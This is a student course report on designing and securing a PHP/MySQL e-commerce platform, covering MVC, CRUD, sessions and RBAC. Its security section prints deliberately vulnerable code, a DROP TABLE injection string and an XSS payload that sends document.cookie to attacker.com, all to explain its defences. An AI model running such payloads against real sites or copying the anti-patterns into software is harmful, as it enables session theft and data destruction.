# CIS324 Web Engineering — Semester Assignment Report
## Topic: Architectural Design, Full-Stack Implementation, and Security Engineering of an E-Commerce & Inventory Management Platform

**Course Code:** CIS324 Web Engineering  
**Student Name:** MD Sabbir Sikder Redwan  
**Student ID / Email:** redwan241-16-043@diu.edu.bd  
**Institution:** Faculty of Science and Information Technology, Department of Computing  
**Application Stack:** PHP 8.x (Custom MVC Architecture, PDO Prepared Statements), MySQL 8.0/MariaDB, Semantic HTML5, CSS3, Vanilla ES6+ JavaScript (Fetch API)

---

# Table of Contents
1. [Question 1: End-to-End Client-Server Architecture & Request-Response Trace](#question-1-end-to-end-client-server-architecture--request-response-trace)
2. [Question 2: Software Development Life Cycle (SDLC) & Web Accessibility Standards](#question-2-software-development-life-cycle-sdlc--web-accessibility-standards)
3. [Question 3: Functional Page Architectures & Core PHP Language Constructs](#question-3-functional-page-architectures--core-php-language-constructs)
4. [Question 4: Normalized Database Architecture, Referential Integrity & Prepared CRUD](#question-4-normalized-database-architecture-referential-integrity--prepared-crud)
5. [Question 5: Server-Side Defense Mechanisms & Threat Vulnerability Analysis](#question-5-server-side-defense-mechanisms--threat-vulnerability-analysis)
6. [Question 6: Asynchronous Web API Design, Fetch Integration & Architectural Trade-Offs](#question-6-asynchronous-web-api-design-fetch-integration--architectural-trade-offs)
7. [Question 7: State Management, Session Hardening & Role-Based Access Control (RBAC)](#question-7-state-management-session-hardening--role-based-access-control-rbac)
8. [Question 8: MVC Architectural Mapping & Comparative Paradigm Analysis](#question-8-mvc-architectural-mapping--comparative-paradigm-analysis)
9. [Question 9: Concluding Architectural Assessment, Limitations & Roadmap](#question-9-concluding-architectural-assessment-limitations--roadmap)

---

## Question 1: End-to-End Client-Server Architecture & Request-Response Trace

### 1.1 Technical Deep Dive: The Life Cycle of a Web Request
When a user accesses the e-commerce store (e.g., typing `http://localhost/Web%20Project/index.php?page=home` or interacting with a product link), a multi-layered sequence of network and computational steps is executed across the World Wide Web (WWW) infrastructure:

```
+--------------------------------------------------------------------------------------------------+
|                                    CLIENT BROWSER (CHROME / FIREFOX)                             |
|  [ User clicks "Add to Cart" or Enters URL ] ---> [ DNS Resolver / Browser Cache Check ]         |
+--------------------------------------------------------------------------------------------------+
                                                 |
                                     (1) HTTP/HTTPS GET / POST
                                                 v
+--------------------------------------------------------------------------------------------------+
|                                    WEB SERVER (APACHE HTTPD / NGINX)                             |
|  - Receives TCP packet on Port 80 / 443                                                          |
|  - Inspects Host header, URL path, and .htaccess configuration                                   |
|  - Identifies target resource as a dynamic PHP script (.php)                                     |
|  - Dispatches execution to PHP FastCGI Process Manager (php-fpm) or mod_php                      |
+--------------------------------------------------------------------------------------------------+
                                                 |
                                     (2) FastCGI / SAPI Handshake
                                                 v
+--------------------------------------------------------------------------------------------------+
|                                      PHP APPLICATION SERVER (ENGINE)                             |
|  - Initializes Execution Environment: Superglobals populated ($_GET, $_POST, $_COOKIE, $_SERVER) |
|  - Executes Front Controller (index.php) -> Starts Hardened Session (session_start)              |
|  - Router resolves action -> Instantiates Controller (e.g., HomeController / CartController)     |
|  - Controller queries Model (e.g., Product::getAll()) via PDO Connection                          |
+--------------------------------------------------------------------------------------------------+
                                                 |
                                     (3) TCP Socket Query (Port 3306)
                                                 v
+--------------------------------------------------------------------------------------------------+
|                                      DATABASE ENGINE (MYSQL / INNODB)                            |
|  - Receives SQL statement with bound parameter placeholders (:category, :id)                     |
|  - Parser verifies SQL syntax -> Query Optimizer selects indexes (e.g., idx_products_category)    |
|  - Storage Engine executes query against Buffer Pool and Disk                                     |
|  - Returns tabular recordset to PHP PDO driver                                                    |
+--------------------------------------------------------------------------------------------------+
                                                 |
                                     (4) Resultset Transmission
                                                 v
+--------------------------------------------------------------------------------------------------+
|                                   PHP VIEW RENDERING & RESPONSE CREATION                         |
|  - Controller merges Model recordset into View templates (views/home/index.php)                  |
|  - Output Buffering compiles final HTML5 markup + sets HTTP Headers (Content-Type, Set-Cookie)   |
|  - Sends completed HTTP 200 OK Response stream back to Web Server                                |
+--------------------------------------------------------------------------------------------------+
                                                 |
                                     (5) HTTP 200 OK Stream
                                                 v
+--------------------------------------------------------------------------------------------------+
|                                     CLIENT BROWSER RENDERING ENGINE                              |
|  - HTML Parser constructs DOM Tree -> CSSOM Tree generated from style.css & custom.css           |
|  - Render Tree computed -> Layout & Paint stages draw elements to screen                         |
|  - JavaScript V8 Engine executes script.js & app.js (Swiper initialization, Fetch event hooks)   |
+--------------------------------------------------------------------------------------------------+
```

### 1.2 Protocol & Pipeline Phase Breakdown
1. **Name Resolution & Connection Establishment:** The browser checks local DNS cache, hosts file, and upstream recursive DNS servers to resolve the domain to an IP address (`127.0.0.1` for local development). A TCP three-way handshake (`SYN`, `SYN-ACK`, `ACK`) establishes the transport layer connection. If TLS/HTTPS is configured, an asymmetric cryptographic handshake negotiates session cipher keys.
2. **HTTP Request Generation:** The client browser serializes an HTTP request containing method (`GET`), URI path, headers (`User-Agent`, `Accept`, `Cookie: CIS324_SESSID=...`), and an optional body payload (for POST or JSON API requests).
3. **Web Server Interception:** Apache intercepts the incoming request. Using the `.htaccess` rules, it enforces security headers (`X-Frame-Options`, `X-Content-Type-Options`) and delegates dynamic requests terminating in `.php` to the PHP Zend Engine via the Server API (SAPI).
4. **PHP Initialization & Routing:** PHP parses the request environment into superglobal arrays. The custom Front Controller (`index.php`) starts the session securely (`session_name('CIS324_SESSID')`), checks session integrity, routes the request parameter to the target controller method, and extracts request parameters.
5. **Database Interaction (PDO):** The controller delegates data access to the corresponding model. The model requests a persistent PDO socket connection from the `Database` singleton, sends pre-compiled SQL queries with typed parameter bindings, and fetches associative arrays (`PDO::FETCH_ASSOC`).
6. **View Assembly & Response Flushing:** PHP evaluates view templates, escapes dynamic values via `htmlspecialchars` (`e()`), combines HTML markup with CSS and JavaScript references, and streams the payload back to Apache. Apache appends network transport headers and flushes the bytes over the TCP socket.
7. **Client-Side Parsing & Rendering:** The browser's Blink/Gecko engine constructs the Document Object Model (DOM) and CSS Object Model (CSSOM), runs layout calculations, renders visual elements, downloads secondary assets asynchronously (`cat-1.jpg`, `p-1.png`), and registers asynchronous event listeners (`app.js`).

---

## Question 2: Software Development Life Cycle (SDLC) & Web Accessibility Standards

### 2.1 Application of SDLC Phases to this E-Commerce Platform
The platform was architected using an **Agile-Iterative SDLC model**, decomposing requirements into distinct lifecycle phases:

```
  +------------------+      +------------------+      +------------------+
  |  1. Planning &   | ---> |   2. Analysis &  | ---> |   3. System &    |
  |   Scope Definition|     |   Req. Engineering|     | Architectural Design
  +------------------+      +------------------+      +------------------+
                                                               |
  +------------------+      +------------------+               v
  |  6. Maintenance  | <--- |   5. Testing &   | <--- +------------------+
  |   & Evolution    |      |  Security Audit  |      |  4. Full-Stack   |
  +------------------+      +------------------+      |  Implementation  |
                                                      +------------------+
```

1. **Planning & Feasibility:** Identified functional goals (multi-category clothing catalog, dynamic session-based shopping cart, atomic database transactions for checkout, administrative inventory management) and technical constraints (pure PHP backend, normalized MySQL database, zero external full-stack frameworks to ensure academic clarity).
2. **Requirements Analysis:** Compiled software requirement specifications (SRS). Mapped functional requirements (FR-1: User authentication with role segregation; FR-2: Product catalog browsing and live stock queries; FR-3: Transactional order placement) and non-functional requirements (NFR-1: Sub-second page response; NFR-2: OWASP Top 10 mitigation; NFR-3: WCAG 2.1 accessibility compliance).
3. **Architectural & Database Design:** Designed a modular Model-View-Controller (MVC) architecture. Normalized the relational schema into Third Normal Form (3NF) across 4 tables (`users`, `products`, `orders`, `order_items`), establishing foreign keys, check constraints, and performance indexes.
4. **Implementation & Asset Integration:** Integrated existing UI templates (`index.html`, `css/style.css`, `js/script.js`) into modular PHP views. Built PDO-backed models with prepared statements, implemented business logic in controllers, developed custom security helper functions, and created REST-like JSON API endpoints.
5. **Testing & Quality Assurance:** Executed unit-style validation testing (RegEx checks for email, phone numbers, and password complexity), integration testing (verifying cart-to-checkout order creation), security penetration checks (SQL injection payloads, XSS test vectors, privilege escalation probing), and responsive cross-browser testing across desktop and mobile viewports.
6. **Deployment & Operations:** Configured Apache `.htaccess` directives for URL rewrites and security header enforcement, generated SQL seed migrations, and built an automated browser-based database provisioning runner (`setup.php`).

---

### 2.2 Three Web Standards & Accessibility Compliance Strategies

#### Strategy 1: Semantic HTML5 Architecture & Landmark Roles
- **Implementation:** Replaced generic `<div>` containers with semantic landmarks: `<header class="header">`, `<nav class="navbar">`, `<section class="products">`, `<main>`, `<article>`, `<aside>`, and `<footer class="footer">`.
- **Accessibility Impact:** Screen readers (e.g., NVDA, JAWS) leverage landmark tags to build a navigation tree, enabling visually impaired users to jump directly to primary content, navigation links, or product lists using landmark shortcut keys (e.g., 'D' key in NVDA). Form controls are explicitly bound to their descriptive labels using `<label for="element_id">`.

#### Strategy 2: Mobile-First Responsive Design & Fluid Breakpoints
- **Implementation:** Configured dynamic viewport scaling via `<meta name="viewport" content="width=device-width, initial-scale=1.0">`. Combined CSS Grid and Flexbox with responsive CSS media queries (`@media (max-width: 900px)`, `@media (max-width: 768px)`, `@media (max-width: 450px)`) to provide fluid adaptation from small mobile viewports (320px) to wide 4K desktop screens.
- **Accessibility Impact:** Satisfies WCAG 2.1 Success Criterion 1.4.10 (Reflow). Users can zoom in up to 400% without horizontal scrollbars appearing or content overlapping. Touch targets for all interactive buttons (`.btn`, `.qty-btn`, icons) maintain a minimum dimension of $44 \times 44\text{ px}$ to accommodate motor-impaired users.

#### Strategy 3: Color Contrast Ratio & Dark Mode Adaptation
- **Implementation:** The brand accent color (`--orange: #ff9500`) against dark backgrounds (`#333`) delivers a contrast ratio exceeding $4.8:1$. Against white backgrounds, text elements utilize deep charcoal (`#333`) and pure black (`#111`), yielding a contrast ratio of $12.6:1$, comfortably surpassing the WCAG AA threshold of $4.5:1$ for normal text and $3:1$ for large headings.
- **Accessibility Impact:** Satisfies WCAG 2.1 Success Criterion 1.4.3 (Contrast Minimum). The responsive theme toggler (`#theme-toggler`) allows users with photophobia, visual fatigue, or astigmatism to invert the luminance scheme dynamically, storing their preference during browsing.

---

## Question 3: Functional Page Architectures & Core PHP Language Constructs

The platform implements 8 dedicated functional pages. Five core user-facing and administrative pages are detailed below with their underlying PHP architectural mechanics:

### 3.1 Page Breakdown & Workflow Analysis

#### Page 1: Dynamic Catalog Storefront (`index.php?page=home`)
- **Purpose:** Serves as the primary public catalog showcasing hero banners, category shortcuts, dynamic product sliders, special deals, and customer feedback.
- **Screenshot Description:** A modern fashion landing page displaying an orange-accented header, interactive search input, category banners ("For Women" and "For Men"), two touch-enabled Swiper product sliders with dynamic pricing and "Add to Cart" buttons, and an active deal-of-the-day countdown clock.
- **Data Flow:** `HomeController::index()` queries `Product::getAll($category, $search)` and `Product::getFeatured()`, passing resultsets into `views/home/index.php`.

#### Page 2: Detailed Product Showcase & Stock Status (`index.php?page=product&id=X`)
- **Purpose:** Presents full technical specifications, garment description, high-resolution imagery, related items, and a real-time inventory stock indicator.
- **Screenshot Description:** A split two-column card view featuring a high-resolution product image on the left, and metadata on the right: category badge, product title, star rating, current and strikethrough price, an inventory status badge ("In Stock (25 units)" or "Low Stock"), an interactive quantity incrementor, and dual "Add to Cart (AJAX)" and fallback submission buttons.
- **Data Flow:** `ProductController::detail()` extracts `$_GET['id']`, validates numeric bounds, fetches product details, and renders `views/product/detail.php`.

#### Page 3: Shopping Cart Management (`index.php?page=cart`)
- **Purpose:** Displays customer items held in server session memory, supports item quantity adjustments, line item removal, subtotal calculation, tax, and shipping fees.
- **Screenshot Description:** A structured data table showing thumbnail images, product names, categories, unit prices, interactive quantity input fields, calculated line subtotals, and a red delete icon. A sticky summary card on the right displays Subtotal, 5% VAT, Shipping fee (with "FREE" indicator if subtotal exceeds $50), Grand Total, and a "Proceed to Checkout" button.
- **Data Flow:** `CartController::index()` reads `$_SESSION['cart']`, fetches product metadata for keys via `Product::getByIds()`, computes totals, and renders `views/cart/index.php`.

#### Page 4: Order Checkout & Validation (`index.php?page=checkout`)
- **Purpose:** Secures customer delivery details, phone contact, and payment preferences before initiating database transaction execution.
- **Screenshot Description:** A two-panel checkout view with a billing form on the left (Full Name, RegEx-validated Phone Number, Detailed Street Address, and radio options for Cash on Delivery, Card, bKash, and Nagad) protected by a hidden CSRF token. The right panel contains a non-editable order item summary breakdown.
- **Data Flow:** `OrderController::checkout()` verifies authentication (`require_auth()`), checks for a non-empty cart, and displays customer details. Form submission targets `OrderController::placeOrder()`.

#### Page 5: Administrative Inventory & Order Dashboard (`index.php?page=admin`)
- **Purpose:** Role-restricted management console for catalog inventory tracking, low-stock threshold alerting, product CRUD, and order fulfillment.
- **Screenshot Description:** A dashboard interface displaying 4 metric cards (Total Products, Low Stock Alerts, Total Orders, Store Revenue), followed by a comprehensive inventory table with product previews, unit prices, stock quantities, stock status pills ("Healthy", "Low Stock", "Out of Stock"), Edit links, and CSRF-protected Delete forms.
- **Data Flow:** `AdminController::dashboard()` enforces administrative role credentials (`require_admin()`), aggregates inventory and order statistics, and renders `views/admin/dashboard.php`.

---

### 3.2 PHP Core Constructs Implemented in Codebase

#### 1. Conditional Statements (`if / elseif / else`, `switch`)
Used extensively for routing requests in the front controller and rendering contextual UI badges based on stock levels:

```php
// File: views/admin/dashboard.php (Lines 94-103)
$qty = (int)$prod['stock_quantity'];
if ($qty === 0) {
    echo '<span class="badge badge-danger">Out of Stock</span>';
} elseif ($qty <= 5) {
    echo '<span class="badge badge-warning">Low Stock (' . $qty . ')</span>';
} else {
    echo '<span class="badge badge-success">Healthy</span>';
}
```

#### 2. Iteration Loops (`foreach`, `for`)
Used to traverse database resultsets and render dynamic UI elements without code duplication:

```php
// File: views/cart/index.php (Lines 44-58)
<?php foreach ($cartData['items'] as $item): ?>
    <tr id="cart-row-<?= $item['product']['id'] ?>">
        <td>
            <img src="<?= e($item['product']['image_url']) ?>" alt="<?= e($item['product']['name']) ?>" class="table-thumb">
            <strong><?= e($item['product']['name']) ?></strong>
        </td>
        <td><?= format_price((float)$item['product']['price']) ?></td>
        <td><?= (int)$item['quantity'] ?></td>
        <td><?= format_price((float)$item['subtotal']) ?></td>
    </tr>
<?php endforeach; ?>
```

#### 3. Indexed & Associative Arrays
Used throughout the application to manage complex structured records:

```php
// File: controllers/CartController.php (Lines 57-64)
return [
    'items'       => $items,         // Indexed array of item records
    'subtotal'    => $subtotal,      // Float
    'tax'         => $tax,           // 5% VAT
    'shipping'    => $shipping,      // Conditional shipping
    'grand_total' => $grandTotal,    // Subtotal + Tax + Shipping
    'item_count'  => array_sum($cart)
];
```

#### 4. Superglobals (`$_GET`, `$_POST`, `$_SESSION`, `$_SERVER`)
Used to capture HTTP request data, track persistent state, and inspect network environments:

```php
// File: controllers/AuthController.php (Lines 60-67)
// Capturing POST request parameters and updating session state
$email = trim($_POST['email'] ?? '');
$password = $_POST['password'] ?? '';

// Session state storage post-authentication
$_SESSION['user'] = [
    'id'    => (int)$user['id'],
    'name'  => $user['name'],
    'email' => $user['email'],
    'role'  => $user['role']
];
```

---

## Question 4: Normalized Database Architecture, Referential Integrity & Prepared CRUD

### 4.1 Schema Normalization Justification (1NF, 2NF, 3NF)
The database schema (`database/schema.sql`) encompasses four core entities: `users`, `products`, `orders`, and `order_items`. Normalization ensures data redundancy is minimized and insertion, update, and deletion anomalies are prevented:

```
+--------------------+            +------------------------+
|       users        |            |        products        |
+--------------------+            +------------------------+
| PK  id             |            | PK  id                 |
|     name           |            |     name               |
|     email (UNIQUE) |            |     category           |
|     password_hash  |            |     price              |
|     role           |            |     stock_quantity     |
+--------------------+            +------------------------+
          |                                   |
          | 1:N                               | 1:N
          v                                   v
+--------------------+            +------------------------+
|       orders       | 1:N        |      order_items       |
+--------------------+----------->+------------------------+
| PK  id             |            | PK  id                 |
| FK  user_id        |            | FK  order_id           |
|     order_number   |            | FK  product_id         |
|     total_amount   |            |     quantity           |
|     order_status   |            |     unit_price         |
+--------------------+            |     subtotal           |
                                  +------------------------+
```

1. **First Normal Form (1NF):** Every column contains atomic (indivisible) values. There are no repeating groups or comma-separated lists (e.g., ordered items are stored in individual rows in `order_items`, rather than stored as a serialized string inside `orders`). Every table has a clearly defined Primary Key (`id`).
2. **Second Normal Form (2NF):** Satisfies 1NF, and all non-key attributes are fully functionally dependent on the primary key. In `order_items`, attributes such as `quantity` and `unit_price` depend entirely on the composite relationship between the order and the product, avoiding partial dependencies.
3. **Third Normal Form (3NF):** Satisfies 2NF, and no transitive functional dependencies exist (non-key columns do not depend on other non-key columns). For example, `orders` stores `user_id` as a foreign key; customer details (name, email) reside exclusively in `users`. Duplicating customer contact info inside `orders` would introduce transitive dependencies and update anomalies.

---

### 4.2 Database Connection & Prepared Statement CRUD Implementations

#### Connection Establishment via PDO Singleton (`models/Database.php`)
```php
$dsn = "mysql:host=127.0.0.1;port=3306;dbname=ecommerce_db;charset=utf8mb4";
$options = [
    PDO::ATTR_ERRMODE            => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
    PDO::ATTR_EMULATE_PREPARES   => false, // Enforces true native prepared statements
];
$pdo = new PDO($dsn, 'root', '', $options);
```

#### CRUD Entity 1: `products` (Admin Inventory Management)
- **Create (INSERT):**
  ```php
  // File: models/Product.php
  $stmt = $this->db->prepare(
      "INSERT INTO products (name, category, price, stock_quantity, description, image_url) 
       VALUES (:name, :category, :price, :stock_quantity, :description, :image_url)"
  );
  $stmt->bindValue(':name', $data['name'], PDO::PARAM_STR);
  $stmt->bindValue(':category', $data['category'], PDO::PARAM_STR);
  $stmt->bindValue(':price', (float)$data['price']);
  $stmt->bindValue(':stock_quantity', (int)$data['stock_quantity'], PDO::PARAM_INT);
  $stmt->bindValue(':description', $data['description'], PDO::PARAM_STR);
  $stmt->bindValue(':image_url', $data['image_url'], PDO::PARAM_STR);
  $stmt->execute();
  ```
- **Read (SELECT):**
  ```php
  // File: models/Product.php
  $stmt = $this->db->prepare("SELECT * FROM products WHERE id = :id LIMIT 1");
  $stmt->bindValue(':id', $id, PDO::PARAM_INT);
  $stmt->execute();
  $product = $stmt->fetch();
  ```
- **Update (UPDATE):**
  ```php
  // File: models/Product.php
  $stmt = $this->db->prepare(
      "UPDATE products SET name = :name, price = :price, stock_quantity = :stock 
       WHERE id = :id"
  );
  $stmt->bindValue(':name', $data['name'], PDO::PARAM_STR);
  $stmt->bindValue(':price', (float)$data['price']);
  $stmt->bindValue(':stock', (int)$data['stock_quantity'], PDO::PARAM_INT);
  $stmt->bindValue(':id', $id, PDO::PARAM_INT);
  $stmt->execute();
  ```
- **Delete (DELETE):**
  ```php
  // File: models/Product.php
  $stmt = $this->db->prepare("DELETE FROM products WHERE id = :id LIMIT 1");
  $stmt->bindValue(':id', $id, PDO::PARAM_INT);
  $stmt->execute();
  ```

#### CRUD Entity 2: `orders` (ACID Transactional Checkout)
```php
// File: models/Order.php
$this->db->beginTransaction();
try {
    // 1. Verify stock availability and lock selected rows
    $checkStmt = $this->db->prepare("SELECT stock_quantity FROM products WHERE id = :id FOR UPDATE");
    $checkStmt->bindValue(':id', $productId, PDO::PARAM_INT);
    $checkStmt->execute();

    // 2. Insert master order record
    $orderStmt = $this->db->prepare(
        "INSERT INTO orders (order_number, user_id, total_amount, shipping_address, shipping_phone) 
         VALUES (:num, :uid, :total, :addr, :phone)"
    );
    $orderStmt->execute([':num' => $orderNum, ':uid' => $userId, ':total' => $total, ':addr' => $address, ':phone' => $phone]);
    $orderId = (int)$this->db->lastInsertId();

    // 3. Insert line items & decrement stock
    $itemStmt = $this->db->prepare("INSERT INTO order_items (order_id, product_id, quantity, unit_price, subtotal) VALUES (?, ?, ?, ?, ?)");
    $itemStmt->execute([$orderId, $productId, $qty, $unitPrice, $subtotal]);

    $stockStmt = $this->db->prepare("UPDATE products SET stock_quantity = stock_quantity - :qty WHERE id = :id");
    $stockStmt->execute([':qty' => $qty, ':id' => $productId]);

    $this->db->commit();
} catch (Exception $e) {
    $this->db->rollBack();
    throw $e;
}
```

---

## Question 5: Server-Side Defense Mechanisms & Threat Vulnerability Analysis

Client-side HTML5 validation (e.g., `required`, `pattern`) provides immediate UI feedback but is trivial to bypass using curl, Postman, or browser developer tools. Therefore, robust server-side validation and sanitization pipelines are strictly implemented in PHP.

### 5.1 Threat Vulnerability Analysis & Mitigation Evidence

```
+-------------------+-----------------------------------+------------------------------------------+
| Threat Category   | Vulnerable Code (Anti-Pattern)    | Hardened Production Code (Implemented)   |
+-------------------+-----------------------------------+------------------------------------------+
| 1. SQL Injection  | $id = $_GET['id'];                | $stmt = $db->prepare(                    |
|    (OWASP A03)    | $sql = "SELECT * FROM products    |     "SELECT * FROM products WHERE id = :id"|
|                   |         WHERE id = $id";          | );                                       |
|                   | $res = $db->query($sql);          | $stmt->bindValue(':id', $id, PDO::PARAM_INT); |
|                   |                                   | $stmt->execute();                        |
+-------------------+-----------------------------------+------------------------------------------+
| 2. Cross-Site     | <h3>Welcome <?= $_GET['user'] ?>  | <h3>Welcome <?= htmlspecialchars(        |
|    Scripting (XSS)| </h3>                             |     $_GET['user'] ?? '', ENT_QUOTES,     |
|    (OWASP A03)    |                                   |     'UTF-8'                              |
|                   |                                   | ) ?></h3>                                |
+-------------------+-----------------------------------+------------------------------------------+
| 3. Weak Credential| $pass = md5($_POST['password']);  | $hash = password_hash(                   |
|    Storage        | // MD5 is broken by rainbow tables|     $password, PASSWORD_BCRYPT,          |
|    (OWASP A02)    | // and lacks salting              |     ['cost' => 10]                       |
|                   |                                   | );                                       |
|                   |                                   | // Verified via password_verify()        |
+-------------------+-----------------------------------+------------------------------------------+
```

### 5.2 Technical Explanations of Defense Mechanisms

1. **SQL Injection Defense (Parameterized Prepared Statements):**  
   In the vulnerable snippet, an input such as `1 OR 1=1; DROP TABLE products;` alters the Abstract Syntax Tree (AST) of the SQL query, giving an attacker complete database control.  
   **Mitigation:** By configuring `PDO::ATTR_EMULATE_PREPARES => false`, the SQL command structure is transmitted and compiled by MySQL *before* the parameter values are sent. Parameters are treated strictly as literals, eliminating any possibility of code injection regardless of user input characters.

2. **Cross-Site Scripting (XSS) Defense (Context-Aware Output Escaping):**  
   If an attacker inputs `<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script>` as their profile name, rendering it unescaped executes arbitrary JavaScript in the victim's session.  
   **Mitigation:** The global helper `e($value)` wraps `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')`. It translates characters with syntactic meaning in HTML (`<`, `>`, `&`, `"`, `'`) into benign HTML entities (`&lt;`, `&gt;`, `&amp;`, `&quot;`, `&#039;`). The browser renders the characters as visual text rather than executable script markup.

3. **Cryptographic Password Security (Adaptive Salting with BCrypt):**  
   Legacy hashing algorithms such as MD5 or SHA-1 are deterministic and vulnerable to precomputed rainbow table attacks and high-speed GPU brute-forcing (billions of hashes per second).  
   **Mitigation:** `password_hash($password, PASSWORD_BCRYPT, ['cost' => 10])` generates a 60-character hash utilizing the OpenBSD Eksblowfish algorithm. It automatically generates a cryptographically secure, pseudo-random salt per user and incorporates an adjustable work factor (`cost`), making brute-force computation economically infeasible.

4. **Input Sanitization & Regular Expression Verification:**  
   Incoming inputs are sanitized via `strip_tags()` and `trim()`. They are subsequently validated using strict Regular Expressions:
   - **Email:** `^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$`
   - **Phone Number:** `^(\+?[0-9]{1,4}[\s-]?)?(\(?[0-9]{2,4}\)?[\s-]?)?[0-9]{3,4}[\s-]?[0-9]{3,6}$`
   - **Password Complexity:** `^(?=.*[a-z])(?=.*[A-Z])(?=.*\d).{8,}$` (enforces $\ge 8$ chars, at least 1 uppercase, 1 lowercase, and 1 digit).

---

## Question 6: Asynchronous Web API Design, Fetch Integration & Architectural Trade-Offs

### 6.1 Server-Side JSON API Endpoint (`controllers/ApiController.php`)
The platform exposes REST-like Web API endpoints responding with `Content-Type: application/json; charset=utf-8`:

```php
// File: controllers/ApiController.php
public function handle(): void {
    $action = $_GET['action'] ?? $_POST['action'] ?? '';
    $input = json_decode(file_get_contents('php://input'), true);
    if (is_array($input)) {
        $_POST = array_merge($_POST, $input);
    }

    if ($action === 'add_to_cart') {
        $productId = (int)($_POST['product_id'] ?? 0);
        $quantity = max(1, (int)($_POST['quantity'] ?? 1));
        
        $product = $this->productModel->getById($productId);
        if (!$product || $product['stock_quantity'] < $quantity) {
            $this->sendJson(['success' => false, 'message' => 'Insufficient stock'], 400);
            return;
        }

        $_SESSION['cart'][$productId] = ($_SESSION['cart'][$productId] ?? 0) + $quantity;
        $cartData = $this->cartController->getCartDetails();

        $this->sendJson([
            'success'    => true,
            'message'    => "'{$product['name']}' added to cart!",
            'cart_count' => $cartData['item_count'],
            'subtotal'   => $cartData['subtotal']
        ], 200);
    }
}
```

---

### 6.2 Client-Side JavaScript Fetch API Implementation (`js/app.js`)
```javascript
// File: js/app.js
async function handleAddToCart(productId, quantity) {
    try {
        const response = await fetch('index.php?page=api&action=add_to_cart', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({ product_id: productId, quantity: quantity })
        });

        const data = await response.json();

        if (data.success) {
            showToast(data.message, 'success');
            updateCartBadge(data.cart_count);
        } else {
            showToast(data.message, 'warning');
        }
    } catch (error) {
        console.error('Fetch communication failed:', error);
        showToast('Network error while updating cart.', 'danger');
    }
}
```

---

### 6.3 Architectural Comparison: Asynchronous Fetch API vs. Traditional Synchronous Form Submission

| Dimension | Modern Asynchronous Fetch / AJAX | Traditional Synchronous Form Submission |
| :--- | :--- | :--- |
| **Performance & Bandwidth** | **High Efficiency:** Transmits only minimal raw data payloads (JSON). Headers and HTML documents are not re-transmitted. | **Low Efficiency:** The browser discards the existing page and downloads the complete HTML DOM, CSS, and script bundles on every action. |
| **User Experience (UX)** | **Fluid & Non-Blocking:** The page state, scroll position, and active animations remain uninterrupted. Instant visual feedback (spinners, toasts) is displayed. | **Disruptive:** Triggers a full browser flash, re-renders the viewport, and resets user scroll position to the top of the page. |
| **Client-Server Coupling** | **Decoupled:** The backend acts as a headless data service returning pure model states. The frontend independently handles presentation logic. | **Tightly Coupled:** The server controller must generate and return complete view templates containing both markup and updated data. |
| **Security Surface** | **Targeted Validation:** Requires strict CORS policies, JSON schema sanitization, and manual CSRF token passing in request headers. | **Standard Form Defense:** Supported natively by standard browser CSRF hidden inputs and server redirects (`POST-Redirect-GET` pattern). |

---

## Question 7: State Management, Session Hardening & Role-Based Access Control (RBAC)

HTTP is inherently a stateless protocol. To preserve user context (authenticated identity, shopping cart items) across requests, server-side session management must be maintained.

### 7.1 State Mechanisms Evaluation: Client Cookies vs. Server Sessions
- **Client-Side Cookies:** Key-value pairs stored directly inside browser storage and transmitted in HTTP request headers. While useful for lightweight, non-sensitive preferences (e.g., active dark/light UI theme), storing sensitive credentials or business data (e.g., cart prices, user role) in cookies exposes the application to client-side tampering, cookie manipulation, and script-based credential harvesting.
- **Server-Side Sessions:** In PHP, session data resides exclusively on the web server's filesystem or in-memory cache (Redis/Memcached). The client receives only an opaque 32-byte pseudo-random identifier (`CIS324_SESSID`). Data stored in `$_SESSION` cannot be read or tampered with by the client, ensuring authority remains with the server.

---

### 7.2 Session Vulnerabilities & Implemented Hardening Measures

```
               [ ATTACK SCENARIO: SESSION FIXATION ]
Attacker forces Known ID ---> Victim logs in with ID ---> Attacker hijacks session
                                        |
                             [ HARDENED MITIGATION ]
                 Login Success -> session_regenerate_id(true)
                   New Crypto Session ID Issued -> Attack Neutralized
```

#### Hardening Measure 1: Session Identifier Regeneration (`session_regenerate_id(true)`)
- **Threat Mitigated:** **Session Fixation Attacks.** In this attack, an adversary tricks an unauthenticated user into browsing with a pre-set session ID (e.g., via URL parameter or XSS). When the victim authenticates, the session elevates privilege while retaining the known session ID, allowing the attacker to access the victim's account.
- **Implementation:** In `AuthController::login()`, immediately upon password validation, PHP invokes `session_regenerate_id(true)`. This generates an entirely new cryptographic session token and deletes the previous unauthenticated session file from the server disk.

#### Hardening Measure 2: HttpOnly, SameSite, and Strict Cookie Directives
- **Threat Mitigated:** **Session Hijacking via Cross-Site Scripting (XSS) & Cross-Site Request Forgery (CSRF).**
- **Implementation (`config/config.php`):**
  ```php
  session_set_cookie_params([
      'lifetime' => 0,          // Session cookie deleted when browser terminates
      'path'     => '/',
      'domain'   => '',
      'secure'   => (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off'), // Transmitted only via TLS
      'httponly' => true,       // Disallows document.cookie access in JavaScript
      'samesite' => 'Lax'       // Blocks third-party cross-origin cookie transmission
  ]);
  ini_set('session.use_only_cookies', 1); // Disables session ID passing via URL queries (?PHPSESSID=...)
  ini_set('session.use_strict_mode', 1);  // Rejects uninitialized session IDs
  ```

---

### 7.3 Role-Based Access Control (RBAC) Architecture
Access permissions are partitioned across two discrete user roles: `customer` and `admin`.

```php
// File: helpers/functions.php
function require_auth(): void {
    if (empty($_SESSION['user']['id'])) {
        set_flash('warning', 'Please sign in to access this feature.');
        redirect('index.php?page=login');
    }
}

function require_admin(): void {
    if (empty($_SESSION['user']['id']) || ($_SESSION['user']['role'] ?? '') !== 'admin') {
        http_response_code(403); // Forbidden
        set_flash('danger', 'Access denied. Administrator privileges required.');
        redirect('index.php?page=home');
    }
}
```
In `AdminController::__construct()`, `require_admin()` is executed before any administrative action can be invoked, ensuring unauthorized customers or unauthenticated guests cannot access inventory CRUD or order fulfillment endpoints.

---

### 7.4 Architectural Trade-Off Analysis: Security vs. Usability & Performance
